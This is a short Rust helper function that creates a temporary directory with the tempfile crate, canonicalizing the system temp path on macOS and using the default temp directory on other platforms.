fn canonical_tempdir() -> std::io::Result<tempfile::TempDir> {
    #[cfg(target_os = "macos")]
    {
        tempfile::tempdir_in(std::env::temp_dir().canonicalize()?)
    }
    #[cfg(not(target_os = "macos"))]
    {
        tempfile::tempdir()
    }
}
